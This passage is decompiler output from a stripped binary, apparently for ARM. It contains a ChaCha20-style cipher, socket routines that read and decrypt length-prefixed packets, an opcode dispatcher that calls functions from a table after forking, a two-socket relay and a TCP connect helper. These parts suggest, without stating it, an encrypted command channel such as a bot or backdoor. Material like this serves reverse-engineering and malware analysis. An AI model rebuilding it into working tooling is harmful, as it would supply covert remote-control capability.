  uint uVar39;
  uint uVar40;
  uint uVar41;
  uint uVar42;
  uint uVar43;
  uint uVar44;
  uint uVar45;
  bool bVar46;
  undefined4 *local_c8;
  uint *local_a0;
  uint *local_9c;
  uint local_80;
  uint local_7c;
  uint local_78;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint local_68;
  undefined4 local_64;
  undefined1 uStack_60;
  undefined1 uStack_5f;
  undefined1 uStack_5e;
  undefined1 uStack_5d;
  undefined1 local_5c;
  undefined1 local_5b;
  undefined1 local_5a;
  undefined1 local_59;
  undefined1 local_58;
  undefined1 local_57;
  undefined1 local_56;
  undefined1 local_55;
  undefined1 local_54;
  undefined1 local_53;
  undefined1 local_52;
  undefined1 local_51;
  undefined1 local_50;
  undefined1 local_4f;
  undefined1 local_4e;
  undefined1 local_4d;
  undefined1 local_4c;
  undefined1 local_4b;
  undefined1 local_4a;
  undefined1 local_49;
  undefined1 local_48;
  undefined1 local_47;
  undefined1 local_46;
  undefined1 local_45;
  undefined1 local_44;
  undefined1 local_43;
  undefined1 local_42;
  undefined1 local_41;
  undefined1 local_40;
  undefined1 local_3f;
  undefined1 local_3e;
  undefined1 local_3d;
  undefined1 local_3c;
  undefined1 local_3b;
  undefined1 local_3a;
  undefined1 local_39;
  undefined1 local_38;
  undefined1 local_37;
  undefined1 local_36;
  undefined1 local_35;
  undefined1 local_34;
  undefined1 local_33;
  undefined1 local_32;
  undefined1 local_31;
  undefined1 local_30;
  undefined1 local_2f;
  undefined1 local_2e;
  undefined1 local_2d;
  undefined1 local_2c;
  undefined1 local_2b;
  undefined1 local_2a;
  undefined1 local_29;
  undefined1 local_28;
  undefined1 local_27;
  undefined1 local_26;
  undefined1 local_25;
  
  if (0 < (int)param_5) {
    uVar36 = *param_2;
    uVar45 = 1;
    uVar43 = param_2[1];
    iVar32 = 0;
    uVar41 = param_2[2];
    iVar27 = -1;
    uVar7 = param_1[7];
    uVar8 = param_1[2];
    uVar9 = param_1[3];
    uVar10 = param_1[6];
    uVar39 = *param_1;
    uVar24 = param_1[1];
    uVar11 = param_1[5];
    uVar1 = param_1[4];
    local_c8 = &local_64;
    uVar12 = 1;
    uVar6 = 0;
    local_a0 = param_4;
    local_9c = param_3;
    do {
      uVar13 = uVar6 | 1;
      if ((int)(uVar6 | 1) < (int)param_5) {
        uVar13 = param_5;
      }
      uVar13 = uVar13 + ~(iVar32 << 6);
      uVar2 = 0x3f;
      if (uVar13 < 0x3f) {
        uVar2 = uVar13;
      }
      uVar3 = uVar45;
      if ((int)uVar45 < (int)param_5) {
        uVar3 = param_5;
      }
      uVar3 = uVar3 + iVar27;
      if (0x3e < uVar3) {
        uVar3 = 0x3f;
      }
      uVar4 = uVar3 + 1 & 0x70;
      local_80 = 0x16;
      local_70 = 0x79622d32;
      uVar20 = 0x3320646e;
      uVar28 = 0x61707865;
      local_68 = 0x6b206574;
      uVar16 = uVar12;
      uVar40 = uVar24;
      uVar22 = uVar8;
      uVar33 = uVar10;
      uVar37 = uVar41;
      uVar44 = uVar9;
      uVar3 = uVar39;
      uVar21 = uVar36;
      local_7c = uVar7;
      local_78 = uVar43;
      local_74 = uVar11;
      local_6c = uVar1;
      do {
        uVar21 = uVar21 ^ uVar20 + uVar40;
        local_74 = local_74 + (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar14 = local_74 ^ uVar40;
        uVar20 = uVar20 + uVar40 + (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar42 = uVar20 ^ (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar38 = local_74 + (uVar42 >> 0x18 | uVar42 << 8);
        local_78 = local_78 ^ local_70 + uVar22;
        uVar33 = uVar33 + (local_78 >> 0x10 | local_78 << 0x10);
        uVar15 = uVar33 ^ uVar22;
        local_70 = local_70 + uVar22 + (uVar15 >> 0x14 | uVar15 << 0xc);
        uVar25 = local_70 ^ (local_78 >> 0x10 | local_78 << 0x10);
        uVar16 = uVar16 ^ uVar28 + uVar3;
        local_6c = local_6c + (uVar16 >> 0x10 | uVar16 << 0x10);
        uVar21 = local_6c ^ uVar3;
        uVar28 = uVar28 + uVar3 + (uVar21 >> 0x14 | uVar21 << 0xc);
        uVar22 = uVar28 ^ (uVar16 >> 0x10 | uVar16 << 0x10);
        local_6c = local_6c + (uVar22 >> 0x18 | uVar22 << 8);
        uVar16 = local_6c ^ (uVar21 >> 0x14 | uVar21 << 0xc);
        uVar37 = uVar37 ^ local_68 + uVar44;
        local_7c = local_7c + (uVar37 >> 0x10 | uVar37 << 0x10);
        uVar21 = local_7c ^ uVar44;
        uVar40 = local_68 + uVar44 + (uVar21 >> 0x14 | uVar21 << 0xc);
        local_68 = uVar40 + (uVar16 >> 0x19 | uVar16 << 7);
        uVar3 = local_68 ^ (uVar25 >> 0x18 | uVar25 << 8);
        local_74 = uVar38 + (uVar3 >> 0x10 | uVar3 << 0x10);
        uVar44 = local_74 ^ (uVar16 >> 0x19 | uVar16 << 7);
        local_68 = local_68 + (uVar44 >> 0x14 | uVar44 << 0xc);
        uVar3 = local_68 ^ (uVar3 >> 0x10 | uVar3 << 0x10);
        local_78 = uVar3 >> 0x18 | uVar3 << 8;
        local_74 = local_74 + (uVar3 >> 0x18 | uVar3 << 8);
        uVar40 = uVar40 ^ (uVar37 >> 0x10 | uVar37 << 0x10);
        uVar3 = local_74 ^ (uVar44 >> 0x14 | uVar44 << 0xc);
        uVar3 = uVar3 >> 0x19 | uVar3 << 7;
        local_7c = local_7c + (uVar40 >> 0x18 | uVar40 << 8);
        uVar21 = local_7c ^ (uVar21 >> 0x14 | uVar21 << 0xc);
        local_70 = local_70 + (uVar21 >> 0x19 | uVar21 << 7);
        uVar44 = local_70 ^ (uVar42 >> 0x18 | uVar42 << 8);
        local_6c = local_6c + (uVar44 >> 0x10 | uVar44 << 0x10);
        uVar21 = local_6c ^ (uVar21 >> 0x19 | uVar21 << 7);
        local_70 = local_70 + (uVar21 >> 0x14 | uVar21 << 0xc);
        uVar16 = local_70 ^ (uVar44 >> 0x10 | uVar44 << 0x10);
        local_6c = local_6c + (uVar16 >> 0x18 | uVar16 << 8);
        uVar44 = local_6c ^ (uVar21 >> 0x14 | uVar21 << 0xc);
        uVar21 = uVar16 >> 0x18 | uVar16 << 8;
        uVar44 = uVar44 >> 0x19 | uVar44 << 7;
        uVar33 = uVar33 + (uVar25 >> 0x18 | uVar25 << 8);
        uVar16 = uVar33 ^ (uVar15 >> 0x14 | uVar15 << 0xc);
        uVar20 = uVar20 + (uVar16 >> 0x19 | uVar16 << 7);
        uVar22 = uVar20 ^ (uVar22 >> 0x18 | uVar22 << 8);
        local_7c = local_7c + (uVar22 >> 0x10 | uVar22 << 0x10);
        uVar16 = local_7c ^ (uVar16 >> 0x19 | uVar16 << 7);
        uVar20 = uVar20 + (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar37 = uVar20 ^ (uVar22 >> 0x10 | uVar22 << 0x10);
        local_7c = local_7c + (uVar37 >> 0x18 | uVar37 << 8);
        uVar22 = local_7c ^ (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar16 = uVar37 >> 0x18 | uVar37 << 8;
        uVar22 = uVar22 >> 0x19 | uVar22 << 7;
        uVar38 = uVar38 ^ (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar28 = uVar28 + (uVar38 >> 0x19 | uVar38 << 7);
        uVar37 = uVar28 ^ (uVar40 >> 0x18 | uVar40 << 8);
        uVar33 = uVar33 + (uVar37 >> 0x10 | uVar37 << 0x10);
        uVar40 = uVar33 ^ (uVar38 >> 0x19 | uVar38 << 7);
        uVar28 = uVar28 + (uVar40 >> 0x14 | uVar40 << 0xc);
        uVar37 = uVar28 ^ (uVar37 >> 0x10 | uVar37 << 0x10);
        uVar33 = uVar33 + (uVar37 >> 0x18 | uVar37 << 8);
        uVar37 = uVar37 >> 0x18 | uVar37 << 8;
        uVar40 = uVar33 ^ (uVar40 >> 0x14 | uVar40 << 0xc);
        local_80 = local_80 - 2;
        uVar40 = uVar40 >> 0x19 | uVar40 << 7;
      } while (2 < local_80);
      iVar17 = uVar37 + uVar41;
      local_28 = (char)iVar17;
      iVar29 = local_78 + uVar43;
      local_2c = (char)iVar29;
      iVar26 = uVar21 + uVar36;
      local_30 = (char)iVar26;
      iVar5 = uVar16 + uVar12;
      local_25 = (char)((uint)iVar17 >> 0x18);
      local_26 = (char)((uint)iVar17 >> 0x10);
      local_27 = (char)((uint)iVar17 >> 8);
      local_29 = (char)((uint)iVar29 >> 0x18);
      local_2a = (char)((uint)iVar29 >> 0x10);
      local_2b = (char)((uint)iVar29 >> 8);
      local_2d = (char)((uint)iVar26 >> 0x18);
      local_2e = (char)((uint)iVar26 >> 0x10);
      local_2f = (char)((uint)iVar26 >> 8);
      local_31 = (char)((uint)iVar5 >> 0x18);
      local_32 = (char)((uint)iVar5 >> 0x10);
      iVar18 = local_6c + uVar1;
      iVar29 = local_74 + uVar11;
      local_34 = (char)iVar5;
      iVar34 = uVar33 + uVar10;
      iVar23 = local_7c + uVar7;
      local_3c = (char)iVar34;
      iVar17 = uVar22 + uVar8;
      local_44 = (char)iVar18;
      local_35 = (char)((uint)iVar23 >> 0x18);
      local_36 = (char)((uint)iVar23 >> 0x10);
      local_37 = (char)((uint)iVar23 >> 8);
      local_39 = (char)((uint)iVar34 >> 0x18);
      iVar26 = uVar44 + uVar9;
      local_3b = (char)((uint)iVar34 >> 8);
      local_3d = (char)((uint)iVar29 >> 0x18);
      local_3e = (char)((uint)iVar29 >> 0x10);
      local_3f = (char)((uint)iVar29 >> 8);
      local_41 = (char)((uint)iVar18 >> 0x18);
      local_48 = (char)iVar26;
      local_43 = (char)((uint)iVar18 >> 8);
      local_45 = (char)((uint)iVar26 >> 0x18);
      local_3a = (char)((uint)iVar34 >> 0x10);
      local_47 = (char)((uint)iVar26 >> 8);
      local_49 = (char)((uint)iVar17 >> 0x18);
      local_4a = (char)((uint)iVar17 >> 0x10);
      local_46 = (char)((uint)iVar26 >> 0x10);
      iVar34 = uVar20 + 0x3320646e;
      local_40 = (char)iVar29;
      iVar29 = local_70 + 0x79622d32;
      iVar26 = uVar40 + uVar24;
      local_42 = (char)((uint)iVar18 >> 0x10);
      iVar30 = local_68 + 0x6b206574;
      local_50 = (char)iVar26;
      iVar18 = uVar3 + uVar39;
      local_4b = (char)((uint)iVar17 >> 8);
      local_4c = (char)iVar17;
      local_4d = (char)((uint)iVar26 >> 0x18);
      local_4f = (char)((uint)iVar26 >> 8);
      local_51 = (char)((uint)iVar18 >> 0x18);
      local_52 = (char)((uint)iVar18 >> 0x10);
      local_53 = (char)((uint)iVar18 >> 8);
      local_55 = (char)((uint)iVar30 >> 0x18);
      local_56 = (char)((uint)iVar30 >> 0x10);
      local_57 = (char)((uint)iVar30 >> 8);
      local_59 = (char)((uint)iVar29 >> 0x18);
      local_5a = (char)((uint)iVar29 >> 0x10);
      local_5b = (char)((uint)iVar29 >> 8);
      iVar17 = uVar28 + 0x61707865;
      uStack_5d = (char)((uint)iVar34 >> 0x18);
      uStack_5e = (char)((uint)iVar34 >> 0x10);
      uStack_5f = (char)((uint)iVar34 >> 8);
      local_64._3_1_ = (char)((uint)iVar17 >> 0x18);
      local_64._0_1_ = (char)iVar17;
      local_64._1_1_ = (char)((uint)iVar17 >> 8);
      local_64._2_1_ = (char)((uint)iVar17 >> 0x10);
      local_33 = (char)((uint)iVar5 >> 8);
      uVar3 = uVar6 + 0x40;
      local_38 = (char)iVar23;
      local_54 = (char)iVar18;
      local_58 = (char)iVar30;
      local_5c = (char)iVar29;
      uStack_60 = (char)iVar34;
      local_4e = (char)((uint)iVar26 >> 0x10);
      if ((uVar13 < 0xf) || ((uint)((int)param_4 - (int)param_3) < 0x10)) {
LAB_00038200:
        do {
          *(byte *)((int)param_4 + uVar6) =
               *(byte *)((int)local_c8 + uVar6) ^ *(byte *)((int)param_3 + uVar6);
          uVar6 = uVar6 + 1;
          if (uVar3 <= uVar6) break;
        } while ((int)uVar6 < (int)param_5);
      }
      else {
        puVar19 = &local_64;
        uVar13 = uVar2 + 1 & 0x70;
        puVar31 = local_a0;
        puVar35 = local_9c;
        do {
          uVar21 = *puVar35;
          uVar44 = puVar35[1];
          uVar16 = puVar35[2];
          uVar22 = puVar35[3];
          puVar35 = puVar35 + 4;
          uVar4 = uVar4 - 0x10;
          uVar37 = *puVar19;
          uVar40 = puVar19[1];
          uVar33 = puVar19[2];
          uVar20 = puVar19[3];
          puVar19 = puVar19 + 4;
          *puVar31 = uVar37 ^ uVar21;
          puVar31[1] = uVar40 ^ uVar44;
          puVar31[4] = uVar33 ^ uVar16;
          puVar31[5] = uVar20 ^ uVar22;
          puVar31 = puVar31 + 4;
        } while (uVar4 != 0);
        if (uVar2 + 1 != uVar13) {
          uVar6 = uVar6 + uVar13;
          goto LAB_00038200;
        }
      }
      local_c8 = local_c8 + -0x10;
      iVar27 = iVar27 + -0x40;
      uVar45 = uVar45 + 0x40;
      local_9c = local_9c + 0x10;
      local_a0 = local_a0 + 0x10;
      bVar46 = uVar12 != (param_5 - 1 >> 6) + 1;
      iVar32 = iVar32 + 1;
      uVar12 = uVar12 + 1;
      uVar6 = uVar3;
    } while (bVar46);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00038230 @ 00038230
// ---------------------------------------------------------

undefined4 FUN_00038230(undefined4 *param_1)

{
  bool bVar1;
  undefined2 uVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  int iVar10;
  undefined4 *puVar11;
  undefined8 uVar12;
  undefined8 local_b0;
  undefined8 uStack_a8;
  undefined8 local_a0;
  undefined8 uStack_98;
  undefined8 local_90;
  undefined8 uStack_88;
  undefined8 local_80;
  undefined8 uStack_78;
  undefined8 local_70;
  undefined8 uStack_68;
  undefined8 local_60;
  undefined8 uStack_58;
  undefined8 local_50;
  undefined8 uStack_48;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined4 local_2c;
  undefined4 local_28;
  
  puVar11 = param_1 + 0x1b;
  uVar8 = *param_1;
  iVar10 = 0;
  uVar6 = 0;
  do {
    iVar3 = FUN_0005dbf0(uVar8,(int)puVar11 + uVar6,8 - uVar6,0x4000);
    if (iVar3 < 1) {
      if (iVar3 == 0) {
        return 0;
      }
      piVar4 = (int *)FUN_0005b1c0();
      if (*piVar4 != 4) {
        if (*piVar4 != 0xb) {
          return 0;
        }
        local_b0 = CONCAT44(1,uVar8);
        iVar3 = FUN_0005e40c(&local_b0,1,1000);
        if ((iVar3 < 1) && (bVar1 = 0xe < iVar10, iVar10 = iVar10 + 1, bVar1)) {
          return 0;
        }
      }
    }
    else {
      uVar6 = iVar3 + uVar6;
      iVar10 = 0;
    }
  } while (uVar6 < 8);
  if (1 < (uint)param_1[0x1d]) {
    FUN_00037b70(param_1 + 5,param_1 + 0xd,puVar11,puVar11,8);
  }
  uVar2 = FUN_0005dbe8(*(undefined2 *)((int)param_1 + 0x6e));
  *(undefined2 *)((int)param_1 + 0x6e) = uVar2;
  uVar8 = FUN_0005dbe0(param_1[0x1c]);
  uVar6 = (uint)*(byte *)((int)param_1 + 0x6d);
  uVar9 = 0;
  param_1[0x1c] = uVar8;
  if (uVar6 < 0x81) {
    local_b0 = 0;
    uStack_a8 = 0;
    local_a0 = 0;
    uStack_98 = 0;
    local_90 = 0;
    uStack_88 = 0;
    local_80 = 0;
    uStack_78 = 0;
    local_70 = 0;
    uStack_68 = 0;
    local_60 = 0;
    uStack_58 = 0;
    local_50 = 0;
    uStack_48 = 0;
    local_40 = 0;
    uStack_38 = 0;
    if (uVar6 != 0) {
      uVar8 = *param_1;
      iVar10 = 0;
      uVar7 = 0;
      do {
        iVar3 = FUN_0005dbf0(uVar8,(int)&local_b0 + uVar7,uVar6 - uVar7,0x4000);
        if (iVar3 < 1) {
          if (iVar3 == 0) {
            return 0;
          }
          piVar4 = (int *)FUN_0005b1c0();
          if (*piVar4 != 4) {
            if (*piVar4 != 0xb) {
              return 0;
            }
            local_28 = 1;
            local_2c = uVar8;
            iVar3 = FUN_0005e40c(&local_2c,1,1000);
            if ((iVar3 < 1) && (bVar1 = 0xe < iVar10, iVar10 = iVar10 + 1, bVar1)) {
              return 0;
            }
          }
        }
        else {
          uVar7 = iVar3 + uVar7;
          iVar10 = 0;
        }
      } while (uVar7 < uVar6);
    }
    uVar12 = FUN_00063720();
    uVar6 = (uint)*(ushort *)((int)param_1 + 0x6e);
    *(undefined8 *)(param_1 + 2) = uVar12;
    iVar10 = thunk_FUN_0005c234(uVar6);
    param_1[0x1a] = iVar10;
    if (iVar10 == 0) {
      uVar9 = 0;
    }
    else {
      if (uVar6 == 0) {
        uVar2 = 0;
        uVar6 = param_1[0x1d];
      }
      else {
        uVar8 = *param_1;
        iVar3 = 0;
        uVar7 = 0;
        do {
          iVar5 = FUN_0005dbf0(uVar8,iVar10 + uVar7,uVar6 - uVar7,0x4000);
          if (iVar5 < 1) {
            if (iVar5 != 0) {
              piVar4 = (int *)FUN_0005b1c0();
              if (*piVar4 == 4) goto LAB_00038464;
              if (*piVar4 == 0xb) {
                local_28 = 1;
                local_2c = uVar8;
                iVar5 = FUN_0005e40c(&local_2c,1,1000);
                if ((0 < iVar5) || (bVar1 = iVar3 < 0xf, iVar3 = iVar3 + 1, bVar1))
                goto LAB_00038464;
              }
            }
            iVar10 = param_1[0x1a];
            goto LAB_00038564;
          }
          uVar7 = iVar5 + uVar7;
          iVar3 = 0;
LAB_00038464:
        } while (uVar7 < uVar6);
        uVar2 = *(undefined2 *)((int)param_1 + 0x6e);
        iVar10 = param_1[0x1a];
        uVar6 = param_1[0x1d];
      }
      if (1 < uVar6) {
        FUN_00037b70(param_1 + 5,param_1 + 0xd,iVar10,iVar10,uVar2);
        uVar2 = *(undefined2 *)((int)param_1 + 0x6e);
        iVar10 = param_1[0x1a];
      }
      iVar3 = FUN_000378cc(iVar10,uVar2);
      uVar9 = 1;
      if (iVar3 != param_1[0x1c]) {
LAB_00038564:
        thunk_FUN_0005b784(iVar10);
        param_1[0x1a] = 0;
        return 0;
      }
    }
  }
  return uVar9;
}


// ---------------------------------------------------------
// Function: FUN_00038580 @ 00038580
// ---------------------------------------------------------

void FUN_00038580(undefined4 param_1,int *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined4 *puVar8;
  int iVar9;
  undefined4 uStack_28;
  undefined *puStack_24;
  int local_20;
  undefined4 local_1c;
  
  if ((param_2 != (int *)0x0) && (3 < (uint)param_2[2])) {
    uVar7 = param_2[2] - 4;
    puVar8 = (undefined4 *)*param_2 + 1;
    uVar1 = *(undefined4 *)*param_2;
    param_2[2] = uVar7;
    *param_2 = (int)puVar8;
    uVar2 = FUN_0005dbe0(uVar1);
    if (uVar2 <= uVar7) {
      *param_2 = (int)puVar8 + uVar2;
      param_2[2] = uVar7 - uVar2;
      iVar3 = thunk_FUN_0005c234(uVar2 + 1);
      if (iVar3 != 0) {
        FUN_00036ff0(iVar3,puVar8,uVar2);
        *(undefined1 *)(iVar3 + uVar2) = 0;
        piVar4 = (int *)FUN_0003a068(6);
        if (piVar4 != (int *)0x0) {
          iVar6 = piVar4[1];
          if (0 < iVar6) {
            iVar9 = 0;
            do {
              iVar5 = *(int *)(*piVar4 + iVar9 * 4);
              if (iVar5 != 0) {
                iVar6 = FUN_0006375c(iVar5,1);
                if (iVar6 == 0) {
                  iVar6 = FUN_0005df3c();
                  if ((iVar6 != -1 && iVar6 + 1 < 0 == SCARRY4(iVar6,1)) && (iVar6 == 0)) {
                    uStack_28 = *(undefined4 *)(*piVar4 + iVar9 * 4);
                    local_1c = 0;
                    puStack_24 = &DAT_00013e23;
                    local_20 = iVar3;
                    FUN_0005df0c(uStack_28,&uStack_28);
                    FUN_00052268(piVar4);
                    software_interrupt(0);
                    do {
                      software_interrupt(0);
                    } while( true );
                  }
                  FUN_00052268(piVar4);
                  thunk_FUN_0005b784(iVar3);
                  return;
                }
                iVar6 = piVar4[1];
              }
              iVar9 = iVar9 + 1;
            } while (iVar9 < iVar6);
            if (0 < iVar6) {
              iVar9 = 0;
              do {
                if (*(int *)(*piVar4 + iVar9 * 4) != 0) {
                  thunk_FUN_0005b784();
                  iVar6 = piVar4[1];
                  *(undefined4 *)(*piVar4 + iVar9 * 4) = 0;
                }
                iVar9 = iVar9 + 1;
              } while (iVar9 < iVar6);
            }
          }
          if (*piVar4 != 0) {
            thunk_FUN_0005b784();
          }
          thunk_FUN_0005b784(piVar4);
        }
        thunk_FUN_0005b784(iVar3);
        return;
      }
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00038744 @ 00038744
// ---------------------------------------------------------

void FUN_00038744(undefined4 param_1,undefined4 *param_2)

{
  byte bVar1;
  byte bVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  int iVar6;
  byte *pbVar7;
  undefined1 *puVar8;
  uint uVar9;
  undefined1 *puVar10;
  code *pcVar11;
  byte *pbVar12;
  undefined4 *puVar13;
  int iVar14;
  uint uVar15;
  uint uVar16;
  undefined1 uVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined4 uVar20;
  undefined4 uVar21;
  undefined4 local_54;
  undefined8 local_50;
  ulonglong local_48;
  int local_40;
  int local_3c;
  
  local_54 = 0;
  local_50 = 0;
  local_48 = 0;
  local_40 = 0;
  local_3c = 0;
  if (param_2 != (undefined4 *)0x0) {
    uVar9 = param_2[2];
    if (3 < uVar9) {
      uVar9 = uVar9 - 4;
      uVar3 = *(undefined4 *)*param_2;
      param_2[2] = uVar9;
      *param_2 = (undefined4 *)*param_2 + 1;
      local_54 = FUN_0005dbe0(uVar3);
    }
    if (uVar9 != 0) {
      pbVar7 = (byte *)*param_2;
      iVar14 = uVar9 - 1;
      uVar3 = 0;
      pbVar12 = pbVar7 + 1;
      bVar1 = *pbVar7;
      param_2[2] = iVar14;
      *param_2 = pbVar12;
      local_50 = CONCAT71(local_50._1_7_,bVar1);
      if (4 < uVar9) {
        uVar3 = *(undefined4 *)(pbVar7 + 1);
        iVar14 = uVar9 - 5;
        pbVar12 = pbVar7 + 5;
        param_2[2] = iVar14;
        *param_2 = pbVar12;
        uVar3 = FUN_0005dbe0(uVar3);
      }
      local_50 = CONCAT44(uVar3,(undefined4)local_50);
      if (iVar14 != 0) {
        uVar9 = (uint)*pbVar12;
        param_2[2] = iVar14 + -1;
        *param_2 = pbVar12 + 1;
        if (iVar14 + -1 == 0) {
          uVar15 = 0;
          uVar18 = 0;
          local_48 = (ulonglong)uVar9;
        }
        else {
          bVar2 = pbVar12[1];
          uVar18 = (uint)bVar2;
          uVar15 = iVar14 - 2;
          param_2[2] = uVar15;
          *param_2 = pbVar12 + 2;
          local_48 = (ulonglong)CONCAT14(bVar2,uVar9);
        }
        if ((uVar9 != 0) && (local_40 = FUN_0005b388(uVar9,0x1c), local_40 != 0)) {
          uVar5 = 0;
          uVar19 = 0;
          uVar20 = 0;
          uVar21 = 0;
          puVar13 = (undefined4 *)(local_40 + 0xc);
          uVar16 = uVar15;
          do {
            uVar17 = 0;
            if (uVar15 < 4) {
              uVar4 = FUN_0005db08(0);
              puVar13[-3] = uVar4;
              if (uVar15 != 0) goto LAB_00038884;
LAB_00038908:
              uVar15 = 0;
            }
            else {
              uVar15 = uVar15 - 4;
              uVar4 = *(undefined4 *)*param_2;
              param_2[2] = uVar15;
              *param_2 = (undefined4 *)*param_2 + 1;
              FUN_0005dbe0(uVar4);
              uVar4 = FUN_0005db08();
              puVar13[-3] = uVar4;
              uVar16 = uVar15;
              if (uVar15 == 0) goto LAB_00038908;
LAB_00038884:
              uVar15 = uVar15 - 1;
              uVar17 = *(undefined1 *)*param_2;
              param_2[2] = uVar15;
              *param_2 = (undefined1 *)*param_2 + 1;
              uVar16 = uVar15;
            }
            *(undefined1 *)(puVar13 + -2) = uVar17;
            uVar9 = uVar9 - 1;
            puVar13[-1] = uVar5;
            *puVar13 = uVar19;
            puVar13[3] = uVar20;
            puVar13[4] = uVar21;
            *(undefined2 *)(puVar13 + -1) = 2;
            *puVar13 = uVar4;
            puVar13 = puVar13 + 6;
          } while (uVar9 != 0);
          if (uVar18 != 0) {
            local_3c = FUN_0005b388(uVar18,0xc);
            if (local_3c == 0) {
              return;
            }
            puVar13 = (undefined4 *)(local_3c + 4);
            do {
              if (uVar16 == 0) {
                uVar9 = 0;
                puVar10 = (undefined1 *)0x0;
                *(undefined1 *)(puVar13 + -1) = 0;
              }
              else {
                puVar8 = (undefined1 *)*param_2;
                uVar9 = uVar16 - 1;
                puVar10 = (undefined1 *)0x0;
                uVar17 = *puVar8;
                param_2[2] = uVar9;
                *param_2 = puVar8 + 1;
                *(undefined1 *)(puVar13 + -1) = uVar17;
                if (4 < uVar16) {
                  uVar5 = *(undefined4 *)(puVar8 + 1);
                  uVar9 = uVar16 - 5;
                  puVar10 = puVar8 + 5;
                  param_2[2] = uVar9;
                  *param_2 = puVar10;
                  uVar15 = FUN_0005dbe0(uVar5);
                  if (uVar9 < uVar15) {
                    puVar10 = (undefined1 *)0x0;
                  }
                  else {
                    uVar9 = uVar9 - uVar15;
                    param_2[2] = uVar9;
                    *param_2 = puVar10 + uVar15;
                    puVar13[1] = uVar15;
                  }
                }
              }
              *puVar13 = puVar10;
              uVar18 = uVar18 - 1;
              puVar13 = puVar13 + 3;
              uVar16 = uVar9;
            } while (uVar18 != 0);
          }
          if (bVar1 != 0xc) {
            pcVar11 = (code *)(&PTR_FUN_0001557c)[bVar1];
            iVar14 = FUN_0005df3c();
            if (iVar14 == 0) {
              FUN_000522d4();
              (*pcVar11)(&local_54);
            }
            else {
              iVar6 = FUN_0005df3c();
              if (iVar6 != 0) {
                return;
              }
              FUN_00063a4c(uVar3);
              FUN_0005e5dc(iVar14);
            }
            FUN_0005b1f4(0);
            FUN_00060e90();
            software_interrupt(0);
            do {
              software_interrupt(0);
            } while( true );
          }
        }
      }
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00038a50 @ 00038a50
// ---------------------------------------------------------

void FUN_00038a50(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  undefined4 uVar9;
  undefined4 uVar10;
  undefined4 uVar11;
  uint local_b8 [4];
  uint local_a8;
  undefined4 uStack_a4;
  uint local_98;
  undefined4 uStack_94;
  uint local_88;
  undefined4 uStack_84;
  uint local_78;
  undefined4 uStack_74;
  uint local_68;
  undefined4 uStack_64;
  uint local_58;
  undefined4 uStack_54;
  uint local_48;
  undefined4 uStack_44;
  undefined4 uStack_38;
  undefined4 uStack_34;
  
  uVar3 = 1 << (param_2 & 0x1f);
  uVar8 = 0;
  uVar9 = 0;
  uVar10 = 0;
  uVar11 = 0;
  uVar4 = 1 << (param_1 & 0x1f);
  uVar5 = param_2;
  if ((int)param_2 < (int)param_1) {
    uVar5 = param_1;
  }
  uVar1 = param_2 >> 5;
  uVar2 = param_1 >> 5;
  do {
    local_b8[0] = uVar8;
    local_b8[1] = uVar9;
    local_a8 = uVar8;
    uStack_a4 = uVar9;
    local_98 = uVar8;
    uStack_94 = uVar9;
    local_88 = uVar8;
    uStack_84 = uVar9;
    local_78 = uVar8;
    uStack_74 = uVar9;
    local_68 = uVar8;
    uStack_64 = uVar9;
    local_58 = uVar8;
    uStack_54 = uVar9;
    local_48 = uVar8;
    uStack_44 = uVar9;
    uStack_38 = uVar10;
    uStack_34 = uVar11;
    local_b8[uVar2] = local_b8[uVar2] | uVar4;
    local_b8[uVar1] = local_b8[uVar1] | uVar3;
    iVar6 = FUN_0005e440(uVar5 + 1,local_b8,0,0);
    if ((iVar6 < 0) ||
       (((local_b8[uVar2] & uVar4) != 0 &&
        ((iVar6 = FUN_000639c4(param_1,param_3,param_4), iVar6 < 1 ||
         (iVar7 = FUN_00063ae8(param_2,param_3,iVar6), iVar7 != iVar6)))))) break;
  } while (((local_b8[uVar1] & uVar3) == 0) ||
          ((iVar6 = FUN_000639c4(param_2,param_3,param_4), 0 < iVar6 &&
           (iVar7 = FUN_00063ae8(param_1,param_3,iVar6), iVar7 == iVar6))));
  FUN_00063784(param_1);
  FUN_00063784(param_2);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00038ba0 @ 00038ba0
// ---------------------------------------------------------

int FUN_00038ba0(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined2 local_28;
  undefined2 local_26;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  
  iVar1 = FUN_0005ddb4(2,1,0);
  if (-1 < iVar1) {
    local_1c = 0;
    local_20 = 0;
    local_28 = 2;
    local_26 = FUN_0005db10(param_2);
    local_24 = param_1;
    iVar2 = FUN_0005da54(iVar1,&local_28);
    if (iVar2 == -1 || iVar2 + 1 < 0 != SCARRY4(iVar2,1)) {
      iVar1 = -1;
    }
    return iVar1;
  }
  return -1;
}


// ---------------------------------------------------------
// Function: FUN_00038c20 @ 00038c20
// ---------------------------------------------------------

bool FUN_00038c20(undefined4 *param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int extraout_r2;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  int local_30;
  undefined4 local_2c;
  
  local_2c = 0;
  local_30 = 0;
  iVar3 = FUN_00051824(param_2,&local_30,1);
  iVar2 = local_30;
  if (iVar3 == 0) {
    uVar7 = DAT_000872c8 ^ DAT_000872b8;
